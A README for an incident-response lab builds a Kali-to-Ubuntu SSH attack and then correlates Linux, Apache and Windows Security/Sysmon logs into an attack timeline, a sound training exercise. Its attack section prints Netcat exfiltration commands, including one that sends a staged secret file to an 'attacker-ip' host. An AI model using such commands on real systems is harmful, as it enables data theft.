
# **Log Correlation in Incident Response (Ubuntu + Kali + Windows)**

Simulate a security breach and correlate logs from multiple sources to reconstruct a complete attack timeline.

The requirement explicitly states that the following logs must be correlated:

* **Syslogs** → Linux/Ubuntu
* **Application Logs** → Apache2
* **Event Logs** → Windows (Security Logs + Sysmon Logs)

The goal is to produce:

* A unified timeline of attacker activity
* Cross-platform log correlation
* A final merged CSV file showing the entire attack sequence

---

# **Table of Contents**

1. [Why This Problem Matters](#why-this-problem-matters)
2. [System Overview](#system-overview)
3. [System Architecture](#system-architecture)
4. [Working Images](#working-images)
5. [How the Problem Was Tested](#how-the-problem-was-tested)
6. [Solution Summary](#solution-summary)
7. [Implementation Steps](#implementation-steps)
8. [Result](#result)
9. [How I Found the Solution](#how-i-found-the-solution)

---

# **Why This Problem Matters**

In real-world cybersecurity operations (SOC / Incident Response teams), analysts never rely on a single machine’s logs.
They correlate logs from:

* Linux servers
* Windows machines
* Applications
* Network sensors
* Firewalls

This project replicates enterprise-level incident response, where:

* An attack occurs on one machine
* Logs from multiple machines are collected
* A combined timeline is generated

This aligns with real-world forensic investigation procedures.

---

# **System Overview**

This project uses three systems, each with a specific role.

---

## **1. Kali Linux — Attacker**

Kali performs the simulated attack:

* Repeated failed SSH attempts
* Successful SSH login
* File discovery
* File exfiltration using Netcat
* Session termination

Purpose of Kali:

**Generate realistic attack logs on Ubuntu.**

---

## **2. Ubuntu — Victim Machine (Log Generator)**

Ubuntu is the compromised machine and produces the main logs.

### Syslogs

Location: `/var/log/syslog`
Contains:

* SSH session logs
* Network and service activity
* Partial Netcat traces
* System events during attack

### Authentication Logs

Location: `/var/log/auth.log`
Contains:

* Failed SSH attempts
* Successful SSH login
* Session open and close

### Application Logs

Location: `/var/log/apache2/access.log`
Included to satisfy the project requirement for application logs.

Purpose of Ubuntu:

**Provide the raw evidence of the attack.**

---

## **3. Windows — Event Log Source**

Windows is included for one critical reason:

Linux does not generate event logs.

The project requires event logs, and Windows provides them through:

* Security Logs
* Sysmon Logs

Windows was not attacked, but provides:

* Baseline activity
* Confirmation that no lateral movement occurred
* A secondary log source for correlation
* Enterprise-style multi-host visibility

Purpose of Windows:

**Supply event logs, enable multi-source correlation, and provide baseline system activity.**

---

## System Architecture

<img width="704" height="459" alt="image" src="https://github.com/user-attachments/assets/13bd3f33-794e-4158-9616-5e74808ed956" />

# **Working Images**

(Add the following screenshots in the provided placeholders.) -- TBD

* Ubuntu file creation
* Kali performing SSH attack
* Successful file exfiltration
* Ubuntu logs (auth.log / syslog)
* Windows Security Logs export
* Windows Sysmon Logs export
* Merged timeline CSV

---

# **How the Problem Was Tested**

A complete attack chain was simulated:

* SSH brute-force attempts
* Successful SSH login
* File discovery (`secret.txt`)
* File staging into `/tmp`
* Exfiltration using Netcat
* SSH session closure

This produced logs in:

* Ubuntu syslogs
* Ubuntu auth logs
* Ubuntu Apache logs
* Windows Security logs
* Windows Sysmon logs

All logs were aggregated and analyzed.

---

# **Solution Summary**

The solution consists of four stages:

1. Simulate an attack from Kali to Ubuntu
2. Collect logs from Ubuntu and Windows
3. Merge logs into a unified timeline
4. Filter for attacker-specific events

This produced a clean, correlated timeline representing the entire incident.

---

# **Implementation Steps**

## 1. Attack Simulation (Kali → Ubuntu)

### File creation on Ubuntu

```bash
echo "Secret data" > ~/secret.txt
```

### Failed SSH attempts from Kali

```bash
ssh testuser@ubuntu-ip
```

### Successful SSH login

The attacker enters the correct password.

### File staging on Ubuntu

```bash
cp secret.txt /tmp/stolen_secret.txt
```

### Data exfiltration

Kali:

```bash
nc -l -p 4444 > hacked.txt
```

Ubuntu (via SSH):

```bash
nc attacker-ip 4444 < /tmp/stolen_secret.txt
```

---

## 2. Log Collection

### Ubuntu logs

```
/var/log/auth.log
/var/log/syslog
/var/log/apache2/access.log
```

### Windows logs (PowerShell export)

```powershell
Get-WinEvent -FilterHashtable @{LogName='Security'} | Export-Csv ...
Get-WinEvent -FilterHashtable @{LogName='Microsoft-Windows-Sysmon/Operational'} | Export-Csv ...
```

---

## 3. Log Correlation and Merging

A Python script was used to:

* Parse timestamps
* Normalize date formats
* Merge logs from Ubuntu and Windows
* Sort all logs chronologically

Output:

```
merged_timeline.csv
```

---

## 4. Filtering

A stricter parser removed:

* Background Ubuntu logs
* Windows noise
* Irrelevant system events

Final output:

```
attack_timeline.csv
```

This file shows only the attacker’s activity.

---

# **Result**

Generated outputs:

* `merged_timeline.csv` – complete logs
* `filtered_timeline_FINAL.csv` – time-limited logs
* `attack_timeline.csv` – final timeline showing attack sequence

The final timeline confirms:

* The attack originated from Kali
* Ubuntu was the only compromised system
* No lateral movement occurred
* Windows system activity remained normal
* Correlation across multiple sources was successful

---

# **How I Found the Solution**

The steps followed mirrored real Incident Response methodology:

1. Identify required log sources (Syslog, Application, Event Logs)
2. Generate a realistic attack scenario
3. Collect logs from all systems
4. Build scripts to merge and correlate timestamps
5. Remove noise through strict filtering
6. Produce an analyst-ready attack timeline

The outcome is a complete, realistic log-correlation analysis.
